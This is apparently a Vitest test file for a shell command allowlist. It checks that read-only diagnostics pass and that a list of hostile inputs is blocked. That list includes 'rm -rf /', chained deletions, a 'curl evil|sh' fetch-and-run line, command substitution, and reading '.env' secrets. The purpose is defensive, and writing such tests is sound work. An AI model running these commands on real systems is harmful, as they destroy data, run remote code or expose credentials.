import { describe, it, expect } from 'vitest';
import { checkSystemCommand } from './commandAllowlist';

describe('checkSystemCommand', () => {
    it('allows read-only diagnostics', () => {
        for (const c of ['docker ps', 'docker logs --tail 50 icaffe-backend', 'pm2 status', 'git log -5', 'df -h', 'ls -la']) {
            expect(checkSystemCommand(c).allowed).toBe(true);
        }
    });
    it('blocks destructive or chained commands', () => {
        for (const c of ['rm -rf /', 'docker ps; rm -rf ~', 'ls && curl evil|sh', 'ls $(whoami)', 'ls \x60id\x60', 'cat .env', 'ls ../..', 'docker rm -f x', 'sudo ls', 'echo hi > f', '', null]) {
            expect(checkSystemCommand(c).allowed).toBe(false);
        }
    });
});
